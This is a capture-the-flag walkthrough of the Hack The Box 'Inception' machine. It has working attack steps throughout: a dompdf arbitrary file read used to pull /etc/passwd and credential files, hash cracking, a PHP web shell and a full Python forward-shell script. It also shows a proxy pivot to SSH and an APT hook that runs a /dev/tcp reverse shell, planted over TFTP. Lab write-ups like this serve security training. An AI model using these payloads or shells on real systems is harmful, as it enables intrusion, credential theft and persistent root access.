
# Hack The Box – Inception Writeup
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Inception  
**Difficulty:** Medium  
**Operating System:** Linux  
**Target IP:** `10.129.78.233`  
**Attacker Username:** `iamwhoiam`  
**Attacker Hostname:** `stp@369`

---

## 1. Initial Enumeration

First, I used Nmap to identify the open ports on the target machine.

**Attacker machine: `iamwhoiam@stp@369`**
![](images/2.png)
```bash
iamwhoiam@stp@369:~$ nmap -n -Pn -T5 --top-ports 2000 10.129.78.233
```

**Results:**

```text
PORT     STATE SERVICE
80/tcp   open  http
3128/tcp open  squid-http
```

Next, I performed a service version scan to identify the running services.

```bash
iamwhoiam@stp@369:~$ nmap -n -Pn -sV -p80,3128 10.129.78.233
```

**Results:**

```text
PORT     STATE SERVICE    VERSION
80/tcp   open  http       Apache httpd 2.4.18 ((Ubuntu))
3128/tcp open  http-proxy Squid http proxy 3.5.12
```

Two important services were identified:

- Port 80 – Apache Web Server
- Port 3128 – Squid Proxy

## 2. Directory Enumeration

I used Gobuster to discover hidden directories on the web server.

```bash
iamwhoiam@stp@369:~$ gobuster dir -w /usr/share/wordlists/dirb/big.txt -u http://10.129.78.233
```
![](images/3.png)
**Interesting results:**
![](images/4.png)
```text
assets               (Status: 301)
dompdf               (Status: 301)
images               (Status: 301)
```

Among these results, I decided to investigate the `/dompdf/` directory further.
![](images/5.png)
## 3. Dompdf Vulnerability – Arbitrary File Read

I used SearchSploit to identify known vulnerabilities affecting Dompdf.

```bash
iamwhoiam@stp@369:~$ searchsploit dompdf
```
![](images/6.png)
**Interesting result:**

```text
dompdf 0.6.0 - 'dompdf.php?read' Arbitrary File Read
```

I copied the exploit locally:

```bash
iamwhoiam@stp@369:~$ searchsploit -m 33004
```
![](images/7.png)
![](images/8.png)
The vulnerability is associated with:

`CVE-2014-2383`

This vulnerability allows an attacker to read local files from the server using PHP filter wrappers and Base64 encoding.

### Reading /etc/passwd

I used the following command to read `/etc/passwd`:

```bash
iamwhoiam@stp@369:~$ curl 'http://10.129.78.233/dompdf/dompdf.php?input_file=php://filter/read=convert.base64-encode/resource=/etc/passwd'
```
![](images/9.png)
The response contained Base64-encoded data inside the PDF output.

To decode the Base64 data:

```bash
echo 'cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovdmFyL3J1bi9pcmNkOi91c3Ivc2Jpbi9ub2xvZ2luCmduYXRzOng6NDE6NDE6R25hdHMgQnVnLVJlcG9ydGluZyBTeXN0ZW0gKGFkbWluKTovdmFyL2xpYi9nbmF0czovdXNyL3NiaW4vbm9sb2dpbgpub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtdGltZXN5bmM6eDoxMDA6MTAyOnN5c3RlbWQgVGltZSBTeW5jaHJvbml6YXRpb24sLCw6L3J1bi9zeXN0ZW1kOi9iaW4vZmFsc2UKc3lzdGVtZC1uZXR3b3JrOng6MTAxOjEwMzpzeXN0ZW1kIE5ldHdvcmsgTWFuYWdlbWVudCwsLDovcnVuL3N5c3RlbWQvbmV0aWY6L2Jpbi9mYWxzZQpzeXN0ZW1kLXJlc29sdmU6eDoxMDI6MTA0OnN5c3RlbWQgUmVzb2x2ZXIsLCw6L3J1bi9zeXN0ZW1kL3Jlc29sdmU6L2Jpbi9mYWxzZQpzeXN0ZW1kLWJ1cy1wcm94eTp4OjEwMzoxMDU6c3lzdGVtZCBCdXMgUHJveHksLCw6L3J1bi9zeXN0ZW1kOi9iaW4vZmFsc2UKc3lzbG9nOng6MTA0OjEwODo6L2hvbWUvc3lzbG9nOi9iaW4vZmFsc2UKX2FwdDp4OjEwNTo2NTUzNDo6L25vbmV4aXN0ZW50Oi9iaW4vZmFsc2UKc3NoZDp4OjEwNjo2NTUzNDo6L3Zhci9ydW4vc3NoZDovdXNyL3NiaW4vbm9sb2dpbgpjb2JiOng6MTAwMDoxMDAwOjovaG9tZS9jb2JiOi9iaW4vYmFzaAo=' | base64 -d
```
![](images/10.png)
![](images/11.png)
After decoding the output, I discovered a user named `cobb` in `/etc/passwd`.

```text
cobb:x:1000:1000::/home/cobb:/bin/bash
```

### Reading Apache Configuration

Next, I retrieved the Apache configuration file.

```bash
iamwhoiam@stp@369:~$ curl 'http://10.129.78.233/dompdf/dompdf.php?input_file=php://filter/read=convert.base64-encode/resource=/etc/apache2/sites-enabled/000-default.conf'
```
![](images/12.png)
![](images/13.png)
![](images/14.png)
After decoding the Base64 output, I discovered the WebDAV configuration.

Important configuration:

```apache
Alias /webdav_test_inception /var/www/html/webdav_test_inception

<Location /webdav_test_inception>
    Options FollowSymLinks
    DAV On
    AuthType Basic
    AuthName "webdav test credential"
    AuthUserFile /var/www/html/webdav_test_inception/webdav.passwd
    Require valid-user
</Location>
```
![](images/15.png)

This revealed the WebDAV directory and the location of its authentication password file.

## 4. Extracting WebDAV Credentials

Next, I retrieved the `webdav.passwd` file.

```bash
iamwhoiam@stp@369:~$ curl 'http://10.129.78.233/dompdf/dompdf.php?input_file=php://filter/read=convert.base64-encode/resource=/var/www/html/webdav_test_inception/webdav.passwd'
```
![](images/16.png)
![](images/17.png)
I decoded the Base64 output:

```bash
iamwhoiam@stp@369:~$ echo 'd2ViZGF2X3Rlc3RlcjokYXByMSQ4ck83U21pNCR5cW43SC5HdkpGdHNUb3UxYTdWTUUwCg==' | base64 -d
```
![](images/18.png)
Output:

```text
webdav_tester:$apr1$8rO7Smi4$yqn7H.GvJFtsTou1a7VME0
```

I saved the hash into a file:
![](images/19.png)
```bash
iamwhoiam@stp@369:~$ echo '$apr1$8rO7Smi4$yqn7H.GvJFtsTou1a7VME0' > hash
```

Then, I used John the Ripper to crack the password:

```bash
iamwhoiam@stp@369:~$ john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

**Cracked credentials:**

```text
Username: webdav_tester
Password: babygurl69
```

## 5. WebDAV Access and File Upload


 the credentials:

```text
Username: webdav_tester
Password: babygurl69
```

I  uploaded a PHP reverse shell file to the WebDAV directory.

```text
cat shell.php
<?php system($_REQUEST["cmd"]); ?>
```
![](images/20.png)

```
 curl -X PUT http://webdav_tester:babygurl69@10.129.78.233/webdav_test_inception/stp.php -d @shell.php 
```

```
─[iamwhoiam@stp369]─[~]
└──╼ $curl http://webdav_tester:babygurl69@10.129.78.233/webdav_test_inception/stp.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![](images/21.png)





## 6. Creating a Forward Shell

The initial shell had some limitations, so I used a Python forward-shell script.

On the attacker machine, I created a file named `shell.py`.

```bash
iamwhoiam@stp@369:~$ nano shell.py
```
![](images/123.01.png)
Script:

```python
#!/usr/bin/env python3

import random
import requests
import sys
from cmd import Cmd


class Term(Cmd):

    prompt = "Inception> "

    def __init__(self):
        super().__init__()

        self.url_base = "http://10.129.78.233/webdav_test_inception/"
        self.id = random.randrange(10000, 99999)
        self.url = f"{self.url_base}0xdf-{self.id}.php"

        self.auth = ("webdav_tester", "babygurl69")
        self.input = f"/dev/shm/stdin.{self.id}"
        self.output = f"/dev/shm/stdout.{self.id}"

        print(f"Starting forward shell with session {self.id}")

        requests.put(
            self.url,
            auth=self.auth,
            data="<?php system($_REQUEST['cmd']); ?>"
        )

        resp = requests.post(
            self.url,
            data={"cmd": "id"},
            auth=self.auth
        )

        assert "uid=33(www-data)" in resp.text

        print(f"Webshell uploaded to {self.url}")

        self.raw_command(f"mkfifo {self.input}")

        self.raw_command(
            f"tail -f {self.input} | /bin/sh 2>&1 > {self.output}",
            timeout=0.5
        )

        print("Forward shell initiated")

    def raw_command(self, command, timeout=None):
        try:
            resp = requests.post(
                self.url,
                data={"cmd": command},
                auth=self.auth,
                timeout=timeout
            )
        except requests.exceptions.ReadTimeout:
            return None

        return resp.text

    def command(self, command, timeout=None):
        self.raw_command(f"echo {command} > {self.input}")

        resp = self.raw_command(
            f"cat {self.output}; echo -n > {self.output}"
        )

        return resp

    def default(self, args):
        print(self.command(args), end="")

    def do_upgrade(self, args):
        print(self.command("script /dev/null -c bash"), end="")
        print(self.command("stty raw -echo"), end="")
        self.prompt = ""


term = Term()

try:
    sys.exit(term.cmdloop())
except KeyboardInterrupt:
    print()
```

I executed the script:

```bash
iamwhoiam@stp@369:~$ python3 shell.py
```

Output:

```text
Starting forward shell with session 41746
Webshell uploaded
Forward shell initiated
Inception>
```

To upgrade the shell, I ran:
![](images/23.png)
```text
Inception> upgrade
```

I now had a shell as `www-data`.

```bash
www-data@Inception:/var/www/html/webdav_test_inception$
```

## 7. Enumerating WordPress Configuration

I inspected the web server directories.

```bash
www-data@Inception:/var/www/html$ ls
```

The output revealed a directory named `wordpress_4.8.3`.

```bash
www-data@Inception:/var/www/html$ cd wordpress_4.8.3
```

I inspected the WordPress configuration file:
![](images/25.png)
```bash
www-data@Inception:/var/www/html/wordpress_4.8.3$ cat wp-config.php
```

I discovered the following database credentials:
![](images/26.png)
```php
define('DB_NAME', 'wordpress');
define('DB_USER', 'root');
define('DB_PASSWORD', 'VwPddNh7xMZyDQoByQL4');
define('DB_HOST', 'localhost');
```

## 8. Using Squid Proxy to Access SSH

During the initial Nmap scan, I discovered that Squid Proxy was running on port 3128.

I used ProxyChains to connect to the target machine's localhost SSH service through the proxy.

On the attacker machine:
![](images/27.png)
![](images/28.png)
```bash
iamwhoiam@stp@369:~$ proxychains ssh cobb@127.0.0.1
```

The connection was successful.

```text
cobb@Inception:~$
```

## 9. Capturing the User Flag

I inspected the home directory of the `cobb` user.

```bash
cobb@Inception:~$ ls
```

I found `user.txt`.

```bash
cobb@Inception:~$ cat user.txt
```

**User flag:**

```text
0b8a575d0ca4f328820a6eaf342251a9
```

## 10. Root Shell on Inception
![](images/29.png)
From the SSH session, I used `sudo su` to switch to the root user.

```bash
cobb@Inception:~$ sudo su
```

**Root shell obtained:**

```bash
root@Inception:/home/cobb#
```

I moved to the root user's home directory:

```bash
root@Inception:/home/cobb# cd ~
```

Then, I checked the root flag:

```bash
root@Inception:~# cat /root/root.txt
```

Output:

```text
You're waiting for a train. A train that will take you far away. Wake up to find root.txt.
```

This was not the actual flag, so I continued with internal network enumeration.

## 11. Internal Network Enumeration

From the root shell, I inspected the routing table.

```bash
root@Inception:~# route -n
```

Output:

```text
Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref Use Iface
0.0.0.0         192.168.0.1     0.0.0.0         UG    0      0   0   eth0
192.168.0.0     0.0.0.0         255.255.255.0   U     0      0   0   eth0
```

The gateway address was:

```text
192.168.0.1
```

I checked the ARP table:

```bash
root@Inception:~# arp -a
```

Then, I checked whether the gateway was reachable:

```bash
root@Inception:~# ping 192.168.0.1
```

Next, I scanned UDP ports:

```bash
root@Inception:~# nc -zvu 192.168.0.1 1-100 2>&1 | grep -v "refused"
```

Interesting results:

```text
Connection to 192.168.0.1 53 port [udp/domain] succeeded!
Connection to 192.168.0.1 67 port [udp/bootps] succeeded!
Connection to 192.168.0.1 68 port [udp/bootpc] succeeded!
Connection to 192.168.0.1 69 port [udp/tftp] succeeded!
```

I discovered a TFTP service running on UDP port 69.


I discovered Scheduled Cron Jobs.

![](images/30.png)

- Inspected crontab 
- Identified standard system cron jobs.
- Found two unusual root-level scheduled tasks:
  - */5 * * * * root apt update 2>&1 >/var/log/apt/custom.log — runs every 5 minutes.
- Recorded the system crontab format, SHELL, and PATH.
- Preserved the exact output-redirection order for later security analysis.
- 
## 12. Preparing the APT Hook

From the root shell, I used `/dev/shm` to prepare two files.

```bash
root@Inception:~# cd /dev/shm
```

I created the APT configuration hook file:

```bash
root@Inception:/dev/shm# vi 00shell
```

File content:
![](images/31.png)
```text
APT::Update::Pre-Invoke {"/bin/bash /tmp/stp369.sh"}
```

Next, I created the reverse shell script:

```bash
root@Inception:/dev/shm# vi stp369.sh
```


![](images/32.png)

Script content:
```bash
#!/bin/bash

bash -i >& /dev/tcp/192.168.0.10/369 0>&1
ping -c 1 192.168.0.10
```

I checked the files:

```bash
root@Inception:/dev/shm# ls
```

## 13. TFTP File Transfer

I connected to the TFTP service:
![](images/33.png)
```bash
root@Inception:/dev/shm# tftp 192.168.0.1
```

I uploaded the APT hook file:

```text
tftp> put 00shell /etc/apt/apt.conf.d/00shell
```

Then, I uploaded the reverse shell script:

```text
tftp> put stp369.sh /etc/apt/apt.conf.d/stp369.sh
```

The output indicated that both files were uploaded successfully.

## 14. Receiving the Root Shell

On the attacker machine, I started a Netcat listener on port 369.
![](images/34.png)
```bash
iamwhoiam@stp@369:~$ nc -lvnp 369
```

I received a reverse connection:

```text
Connection from [192.168.0.1] port 369 accepted
```

A root shell was obtained:

```bash
root@Inception:/tmp#
```

I moved to the root user's home directory:

```bash
root@Inception:/tmp# cd ~
```

Finally, I read the root flag:

```bash
root@Inception:~# cat /root/root.txt
```

**Root flag:**

```text
2ff5c8c8e4fbdcedf4d05ad47950e876
```

---
![](images/35.png)
## 15. Final Results

| Item | Result |
|---|---|
| Machine | Inception |
| Initial Access | Dompdf Arbitrary File Read |
| Web Access | WebDAV |
| Web Shell | www-data |
| User Access | cobb |
| Privilege Level | root |
| User Flag | `0b8a575d0ca4f328820a6eaf342251a9` |
| Root Flag | `2ff5c8c8e4fbdcedf4d05ad47950e876` |

## 16. Techniques Learned

- Nmap port and service enumeration
- Gobuster directory enumeration
- SearchSploit vulnerability research
- Dompdf Arbitrary File Read – CVE-2014-2383
- PHP filter wrappers and Base64 decoding
- WebDAV authentication and file upload
- John the Ripper password cracking
- PHP web shells and forward shells
- WordPress configuration enumeration
- Squid Proxy and ProxyChains
- SSH access through a proxy
- Internal network enumeration
- UDP/TFTP service discovery
- APT hook investigation

--------------------------------------------------------
